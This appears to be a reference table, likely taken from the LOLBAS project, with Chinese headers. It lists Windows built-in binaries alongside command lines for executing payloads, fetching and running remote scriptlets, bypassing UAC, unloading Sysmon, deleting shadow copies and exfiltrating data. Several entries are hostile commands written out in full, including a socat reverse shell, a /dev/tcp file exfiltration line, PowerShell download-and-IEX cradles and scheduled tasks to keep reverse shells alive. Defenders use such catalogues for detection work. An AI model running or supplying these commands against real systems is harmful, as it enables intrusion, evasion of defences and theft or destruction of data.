| `Powershell.exe` | `powershell.exe -ep bypass -ec IgBXAGUAIAA8ADMAIABMAE8ATABCAEEAUwAiAA==` | Execute PowerShell cmdlets, .NET code, and just about anything else your heart d | User |
| `AddinUtil.exe` | `C:\Windows\Microsoft.NET\Framework\v4.0.30319\AddinUtil.exe -AddinRoot:.` | Proxy execution of malicious serialized payload | User |
| `At.exe` | `C:\Windows\System32\at.exe 09:00 /interactive /every:m,t,w,th,f,s,su {CMD}` | Create a recurring task, to eg. to keep reverse shell session(s) alive | Local Admin |
| `Atbroker.exe` | `ATBroker.exe /start malware` | Executes code defined in registry for a new AT. Modifications must be made to th | User |
| `Bash.exe` | `bash.exe -c "{CMD}"` | Performs execution of specified file, can be used as a defensive evasion. | User |
| `Bash.exe` | `bash.exe -c "socat tcp-connect:192.168.1.9:66 exec:sh,pty,stderr,setsid,sigint,sane"` | Performs execution of specified file, can be used as a defensive evasion. | User |
| `Bash.exe` | `bash.exe -c 'cat {PATH:.zip} > /dev/tcp/192.168.1.10/24'` | Performs execution of specified file, can be used as a defensive evasion. | User |
| `Bash.exe` | `bash.exe` | Execute a payload as a child process of `bash.exe` while masquerading as WSL. | User |
| `Bitsadmin.exe` | `bitsadmin /create 1 & bitsadmin /addfile 1 c:\windows\system32\cmd.exe c:\data\playfolder\cmd.exe & bitsadmin /SetNotifyCmdLine 1 c:\data\playfolder\cmd.exe NUL` | Execute binary file specified. Can be used as a defensive evasion. | User |
| `CertOC.exe` | `certoc.exe -LoadDLL {PATH_ABSOLUTE:.dll}` | Execute code within DLL file | User |
| `Change.exe` | `change.exe user` | Execute an arbitrary executable via trusted system executable. | User |
| `Cmstp.exe` | `cmstp.exe /ni /s {PATH_ABSOLUTE:.inf}` | Execute code hidden within an inf file. Download and run scriptlets from interne | User |
| `Cmstp.exe` | `cmstp.exe /nf` | Proxy execution of a malicious DLL via registry modification. | Administrator |
| `Conhost.exe` | `conhost.exe {CMD}` | Use conhost.exe as a proxy binary to evade defensive counter-measures | User |
| `Conhost.exe` | `conhost.exe --headless {CMD}` | Specify --headless parameter to hide child process window (if applicable) | User |
| `Control.exe` | `control.exe {PATH_ABSOLUTE:.cpl}` | Use to execute code and bypass application whitelisting | User |
| `CustomShellHost.exe` | `CustomShellHost.exe` | Can be used to evade defensive counter-measures | User |
| `Diantz.exe` | `diantz /f {PATH:.ddf}` | Bypass command-line based detections | User |
| `Diskshadow.exe` | `diskshadow> exec {PATH:.exe}` | Use diskshadow to bypass defensive counter measures | User |
| `Dnscmd.exe` | `dnscmd.exe dc1.lab.int /config /serverlevelplugindll {PATH_SMB:.dll}` | Remotely inject dll to dns server | DNS admin |
| `Explorer.exe` | `explorer.exe /root,"{PATH_ABSOLUTE:.exe}"` | Performs execution of specified file with explorer parent process breaking the p | User |
| `Explorer.exe` | `explorer.exe {PATH_ABSOLUTE:.exe}` | Performs execution of specified file with explorer parent process breaking the p | User |
| `Extexport.exe` | `Extexport.exe {PATH_ABSOLUTE:folder} foo bar` | Execute dll file | User |
| `Forfiles.exe` | `forfiles /p c:\windows\system32 /m notepad.exe /c "{CMD}"` | Use forfiles to start a new process to evade defensive counter measures | User |
| `Fsutil.exe` | `fsutil.exe trace decode` | Spawn a pre-planted executable from fsutil.exe. | User |
| `Ftp.exe` | `echo !{CMD} > ftpcommands.txt && ftp -s:ftpcommands.txt` | Spawn new process using ftp.exe. Ftp.exe runs cmd /C YourCommand | User |
| `Gpscript.exe` | `Gpscript /logon` | Add local group policy logon script to execute file and hide from defensive coun | Administrator |
| `Gpscript.exe` | `Gpscript /startup` | Add local group policy logon script to execute file and hide from defensive coun | Administrator |
| `Hh.exe` | `HH.exe {PATH_ABSOLUTE:.exe}` | Execute process with HH.exe | User |
| `Hh.exe` | `HH.exe {REMOTEURL:.chm}` | Execute commands with HH.exe | User |
| `Ie4uinit.exe` | `ie4uinit.exe -BaseSettings` | Get code execution by copy files to another location | User |
| `iediagcmd.exe` | `set windir=c:\test& cd "C:\Program Files\Internet Explorer\" & iediagcmd.exe /out:{PATH_ABSOLUTE:.cab}` | Spawn a pre-planted executable from iediagcmd.exe. | User |
| `Ieexec.exe` | `ieexec.exe {REMOTEURL:.exe}` | Download and run attacker code from remote location | User |
| `Infdefaultinstall.exe` | `InfDefaultInstall.exe {PATH:.inf}` | Code execution | Admin |
| `Installutil.exe` | `InstallUtil.exe /logfile= /LogToConsole=false /U {PATH:.dll}` | Use to execute code and bypass application whitelisting | User |
| `Makecab.exe` | `makecab /F {PATH:.ddf}` | Bypass command-line based detections | User |
| `Mavinject.exe` | `MavInject.exe 3110 /INJECTRUNNING {PATH_ABSOLUTE:.dll}` | Inject dll file into running process | User |
| `Microsoft.Workflow.Compiler.exe` | `Microsoft.Workflow.Compiler.exe {PATH} {PATH:.log}` | Compile and run code | User |
| `Microsoft.Workflow.Compiler.exe` | `Microsoft.Workflow.Compiler.exe {PATH} {PATH:.log}` | Compile and run code | User |
| `Mmc.exe` | `mmc.exe -Embedding {PATH_ABSOLUTE:.msc}` | Configure a snap-in to load a COM custom class (CLSID) that has been added to th | User |
| `Mofcomp.exe` | `mofcomp.exe {PATH_ABSOLUTE:.mof}` | Threat actors can use mofcomp.exe to register a malicious MOF file as a new clas | User |
| `Msbuild.exe` | `msbuild.exe {PATH:.csproj}` | Compile and run code | User |
| `Msbuild.exe` | `msbuild.exe /logger:TargetLogger,{PATH_ABSOLUTE:.dll};MyParameters,Foo` | Execute DLL | User |
| `Msbuild.exe` | `msbuild.exe {PATH:.proj}` | Execute project file that contains XslTransformation tag parameters | User |
| `Msbuild.exe` | `msbuild.exe @{PATH:.rsp}` | Bypass command-line based detections | User |
| `Msconfig.exe` | `Msconfig.exe -5` | Code execution using Msconfig.exe | Administrator |
| `Msdt.exe` | `msdt.exe -path C:\WINDOWS\diagnostics\index\PCWDiagnostic.xml -af {PATH_ABSOLUTE:.xml} /skip TRUE` | Execute code | User |
| `Msedge.exe` | `msedge.exe --disable-gpu-sandbox --gpu-launcher="{CMD} &&"` | Executes a process under a trusted Microsoft signed binary | User |
| `Mshta.exe` | `mshta.exe {PATH:.hta}` | Execute code | User |
| `Mshta.exe` | `mshta.exe vbscript:Close(Execute("GetObject(""script:{REMOTEURL:.sct}"")"))` | Execute code | User |
| `Mshta.exe` | `mshta.exe javascript:a=GetObject("script:{REMOTEURL:.sct}").Exec();close();` | Execute code | User |
| `Msiexec.exe` | `msiexec /quiet /i {PATH:.msi}` | Execute custom made msi file with attack code | User |
| `Msiexec.exe` | `msiexec /q /i {REMOTEURL}` | Execute custom made msi file with attack code from remote server | User |
| `Msiexec.exe` | `msiexec /y {PATH_ABSOLUTE:.dll}` | Execute dll files | User |
| `Msiexec.exe` | `msiexec /z {PATH_ABSOLUTE:.dll}` | Execute dll files | User |
| `Msiexec.exe` | `msiexec /i {PATH_ABSOLUTE:.msi} TRANSFORMS="{REMOTEURL:.mst}" /qb` | Install trusted and signed msi file, with additional attack code as transformati | User |
| `Netsh.exe` | `netsh.exe add helper {PATH_ABSOLUTE:.dll}` | Proxy execution of .dll | Admin |
| `Odbcconf.exe` | `odbcconf /a {REGSVR {PATH_ABSOLUTE:.dll}}` | Execute a DLL file using technique that can evade defensive counter measures | User |
| `Odbcconf.exe` | `odbcconf INSTALLDRIVER "lolbas-project\|Driver={PATH_ABSOLUTE:.dll}\|APILevel=2"
odbcconf configsysdsn "lolbas-project" "DSN=lolbas-project"` | Execute dll file using technique that can evade defensive counter measures | User |
| `Odbcconf.exe` | `odbcconf -f {PATH:.rsp}` | Execute dll file using technique that can evade defensive counter measures | Administrator |
| `OfflineScannerShell.exe` | `OfflineScannerShell` | Can be used to evade defensive countermeasures or to hide as a persistence mecha | Administrator |
| `Pcalua.exe` | `pcalua.exe -a {PATH:.exe}` | Proxy execution of binary | User |
| `Pcalua.exe` | `pcalua.exe -a {PATH_SMB:.dll}` | Proxy execution of remote dll file | User |
| `Pcalua.exe` | `pcalua.exe -a {PATH_ABSOLUTE:.cpl} -c Java` | Execution of CPL files | User |
| `Pcwrun.exe` | `Pcwrun.exe {PATH_ABSOLUTE:.exe}` | Proxy execution of binary | User |
| `Pcwrun.exe` | `Pcwrun.exe /../../$(calc).exe` | Proxy execution of binary | User |
| `Pnputil.exe` | `pnputil.exe -i -a {PATH_ABSOLUTE:.inf}` | Add malicious driver | Administrator |
| `Presentationhost.exe` | `Presentationhost.exe {PATH_ABSOLUTE:.xbap}` | Execute code within XBAP files | User |
| `Provlaunch.exe` | `provlaunch.exe LOLBin` | Executes arbitrary command | Administrator |
| `Query.exe` | `query.exe user` | Execute an arbitrary executable via trusted system executable. | User |
| `Rasautou.exe` | `rasautou -d {PATH:.dll} -p export_name -a a -e e` | Execute DLL code | User, Administrator in Windows 8 |
| `Regasm.exe` | `regasm.exe /U {PATH:.dll}` | Execute code and bypass Application whitelisting | User |
| `Register-cimprovider.exe` | `Register-cimprovider -path {PATH_ABSOLUTE:.dll}` | Execute code within dll file | User |
| `Regsvcs.exe` | `regsvcs.exe {PATH:.dll}` | Execute dll file and bypass Application whitelisting | User |
| `Regsvr32.exe` | `regsvr32 /s /n /u /i:{REMOTEURL:.sct} scrobj.dll` | Execute code from remote scriptlet, bypass Application whitelisting | User |
| `Regsvr32.exe` | `regsvr32.exe /s /u /i:{PATH:.sct} scrobj.dll` | Execute code from scriptlet, bypass Application whitelisting | User |
| `Regsvr32.exe` | `regsvr32.exe /s {PATH:.dll}` | Execute DLL file | User |
| `Regsvr32.exe` | `regsvr32.exe /u /s {PATH:.dll}` | Execute DLL file | User |
| `Reset.exe` | `reset.exe session` | Execute an arbitrary executable via trusted system executable. | User |
| `Rundll32.exe` | `rundll32.exe {PATH},EntryPoint` | Execute DLL file | User |
| `Rundll32.exe` | `rundll32.exe {PATH_SMB:.dll},EntryPoint` | Execute DLL from SMB share. | User |
| `Rundll32.exe` | `rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();GetObject("script:{REMOTEURL}")` | Execute code from Internet | User |
| `Rundll32.exe` | `rundll32.exe -sta {CLSID}` | Execute a DLL/EXE COM server payload or ScriptletURL code. | User |
| `Runexehelper.exe` | `runexehelper.exe {PATH_ABSOLUTE:.exe}` | Executes arbitrary code | User |
| `Runonce.exe` | `Runonce.exe /AlternateShellStartup` | Persistence, bypassing defensive counter measures | Administrator |
| `Runscripthelper.exe` | `runscripthelper.exe surfacecheck \\?\{PATH_ABSOLUTE:.txt} {PATH_ABSOLUTE:folder}` | Bypass constrained language mode and execute Powershell script | User |
| `Schtasks.exe` | `schtasks /create /sc minute /mo 1 /tn "Reverse shell" /tr "{CMD}"` | Create a recurring task to keep reverse shell session(s) alive | User |
| `Schtasks.exe` | `schtasks /create /s targetmachine /tn "MyTask" /tr "{CMD}" /sc daily` | Create a remote task to run daily relative to the the time of creation | Administrator |
| `scp.exe` | `scp.exe -o ProxyCommand="{CMD}" . localhost:.` | Proxy execution of specified command, can be used as a defensive evasion. | User |
| `scp.exe` | `scp.exe -S "{CMD}" . localhost:.` | Proxy execution of specified command, can be used as a defensive evasion. | User |
| `scp.exe` | `scp -o PKCS11Provider="{PATH_SMB:.dll}" . win@github.com:.` | Performs indirect execution of a specified DLL from a remote share, can be used  | User |
| `Scriptrunner.exe` | `Scriptrunner.exe -appvscript {PATH:.exe}` | Execute binary through proxy binary to evade defensive counter measures | User |
| `Scriptrunner.exe` | `ScriptRunner.exe -appvscript {PATH_SMB:.cmd}` | Execute binary through proxy binary from external server to evade defensive coun | User |
| `Setres.exe` | `setres.exe -w 800 -h 600` | Executes arbitrary code | User |
| `SettingSyncHost.exe` | `SettingSyncHost -LoadAndRunDiagScript {PATH:.exe}` | Can be used to evade defensive countermeasures or to hide as a persistence mecha | User |
| `SettingSyncHost.exe` | `SettingSyncHost -LoadAndRunDiagScriptNoCab {PATH:.bat}` | Can be used to evade defensive countermeasures or to hide as a persistence mecha | User |
| `Sftp.exe` | `sftp -o ProxyCommand="{CMD}" .` | Proxy execution of specified command, can be used as a defensive evasion. | User |
| `Sftp.exe` | `sftp -D "{CMD}"` | Proxy execution of specified command, can be used as a defensive evasion. | User |
| `Sigverif.exe` | `sigverif.exe` | Execute arbitrary programs through a trusted Microsoft-signed binary to bypass a | User |
| `ssh.exe` | `ssh localhost "{CMD}"` | Execute specified command, can be used for defense evasion. | User |
| `ssh.exe` | `ssh -o ProxyCommand="{CMD}" .` | Performs execution of specified file, can be used as a defensive evasion. | User |
| `ssh.exe` | `ssh -o PKCS11Provider="\\\\127.0.0.1\\Temp\\example.dll" win@github.com` | Performs indirect execution of a specified DLL from a remote share, can be used  | User |
| `Stordiag.exe` | `stordiag.exe` | Possible defence evasion purposes. | User |
| `Stordiag.exe` | `stordiag.exe` | Possible defence evasion purposes. | User |
| `SyncAppvPublishingServer.exe` | `SyncAppvPublishingServer.exe "n;(New-Object Net.WebClient).DownloadString('{REMOTEURL:.ps1}') \| IEX"` | Use SyncAppvPublishingServer as a Powershell host to execute Powershell code. Ev | User |
| `Ttdinject.exe` | `TTDInject.exe /ClientParams "7 tmp.run 0 0 0 0 0 0 0 0 0 0" /Launch "{PATH:.exe}"` | Spawn process using other binary | Administrator |
| `Ttdinject.exe` | `ttdinject.exe /ClientScenario TTDRecorder /ddload 0 /ClientParams "7 tmp.run 0 0 0 0 0 0 0 0 0 0" /launch "{PATH:.exe}"` | Spawn process using other binary | Administrator |
| `Tttracer.exe` | `tttracer.exe {PATH_ABSOLUTE:.exe}` | Spawn process using other binary | Administrator |
| `Unregmp2.exe` | `rmdir %temp%\lolbin /s /q 2>nul & mkdir "%temp%\lolbin\Windows Media Player" & copy C:\Windows\System32\calc.exe "%temp%\lolbin\Windows Media Player\wmpnscfg.ex` | Proxy execution of binary | User |
| `Verclsid.exe` | `verclsid.exe /S /C {CLSID}` | Run a COM object created in registry to evade defensive counter measures | User |
| `Wab.exe` | `wab.exe` | Execute dll file. Bypass defensive counter measures | Administrator |
| `wbemtest.exe` | `wbemtest.exe` | Execute arbitrary commands through WMI classes | Any |
| `winget.exe` | `winget.exe install --manifest {PATH:.yml}` | Download and execute an arbitrary file from the internet | Local Administrator - required to enable local manifest setting |
| `Wlrmdr.exe` | `wlrmdr.exe -s 3600 -f 0 -t _ -m _ -a 11 -u {PATH:.exe}` | Use wlrmdr as a proxy binary to evade defensive countermeasures | User |
| `Wmic.exe` | `wmic.exe process call create "{CMD}"` | Execute binary from wmic to evade defensive counter measures | User |
| `Wmic.exe` | `wmic.exe /node:"192.168.0.1" process call create "{CMD}"` | Execute binary on a remote system | User |
| `Wmic.exe` | `wmic.exe process get brief /format:"{REMOTEURL:.xsl}"` | Execute binary on remote system | User |
| … | 另有 146 条，见上游 | | |

## Reconnaissance（4）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `Pktmon.exe` | `pktmon.exe start --etw` | use this a built in network sniffer on windows 10 to capture senstive traffic | Administrator |
| `Pktmon.exe` | `pktmon.exe filter add -p 445` | Look for interesting traffic such as telent or FTP | Administrator |
| `Psr.exe` | `psr.exe /start /output {PATH_ABSOLUTE:.zip} /sc 1 /gui 0` | Can be used to take screenshots of the user environment | User |
| `Nmcap.exe` | `nmcap.exe /network * /capture /file {PATH_ABSOLUTE:.cap}` | Capture network traffic on windows to collect sensitive data. | Administrator |

## Tamper（7）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `Cipher.exe` | `cipher /w:{PATH_ABSOLUTE:folder}` | Can be used to forensically erase a file. | User |
| `Cipher.exe` | `cipher.exe /e {PATH_ABSOLUTE}` | Can be used to impair defences by e.g. encrypting a critical EDR solution file. | Admin |
| `fltMC.exe` | `fltMC.exe unload SysmonDrv` | Defense evasion | Admin |
| `Fsutil.exe` | `fsutil.exe file setZeroData offset=0 length=9999999999 {PATH_ABSOLUTE}` | Can be used to forensically erase a file | User |
| `Fsutil.exe` | `fsutil.exe usn deletejournal /d c:` | Can be used to hide file creation activity | User |
| `Fsutil.exe` | `fsutil.exe file createnew {PATH_ABSOLUTE} {LENGTH_IN_BYTES}` | Exhaust available disk space to impair defensive tools (preventing Windows Defen | User |
| `Vssadmin.exe` | `vssadmin delete shadows /all /quiet` | Destroy shadow copies to prevent file and system recovery, a technique commonly  | Administrator |

## UAC Bypass（9）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `ComputerDefaults.exe` | `ComputerDefaults.exe` | Execute a binary or script as a high-integrity process without a UAC prompt. | User |
| `Eudcedit.exe` | `eudcedit` | Execute a binary or script as a high-integrity process without a UAC prompt. | Administrator |
| `Eventvwr.exe` | `eventvwr.exe` | Execute a binary or script as a high-integrity process without a UAC prompt. | User |
| `Eventvwr.exe` | `ysoserial.exe -o raw -f BinaryFormatter - g DataSet -c "{CMD}" > RecentViews & copy RecentViews %LOCALAPPDATA%\Microsoft\EventV~1\RecentViews & eventvwr.exe` | Execute a command to bypass security restrictions that limit the use of command- | Administrator |
| `iscsicpl.exe` | `c:\windows\syswow64\iscsicpl.exe` | Execute a custom DLL via a trusted high-integrity process without a UAC prompt. | User |
| `iscsicpl.exe` | `iscsicpl.exe` | Execute a binary or script as a high-integrity process without a UAC prompt. | User |
| `Mmc.exe` | `mmc.exe gpedit.msc` | Modify HKCU\Environment key in Registry with COR profiler values then launch MMC | Administrator |
| `Wsreset.exe` | `wsreset.exe` | Execute a binary or script as a high-integrity process without a UAC prompt. | User |
| `odbcad32.exe` | `odbcad32.exe` | Execute a binary as a high-integrity process without a UAC prompt. | User |

## Upload（5）

| 二进制 | 命令 | 用途 | 权限 |
|---|---|---|---|
| `CertReq.exe` | `CertReq -Post -config {REMOTEURL} {PATH_ABSOLUTE}` | Upload | User |
| `Cmd.exe` | `type {PATH_ABSOLUTE} > {PATH_SMB}` | Upload a file to a WebDAV server | User |
| `ConfigSecurityPolicy.exe` | `ConfigSecurityPolicy.exe {PATH_ABSOLUTE} {REMOTEURL}` | Upload file | User |
| `DataSvcUtil.exe` | `DataSvcUtil /out:{PATH_ABSOLUTE} /uri:{REMOTEURL}` | Upload file | User |
| `TestWindowRemoteAgent.exe` | `TestWindowRemoteAgent.exe start -h {your-base64-data}.example.com -p 8000` | Attackers may utilize this to exfiltrate data over DNS | User |
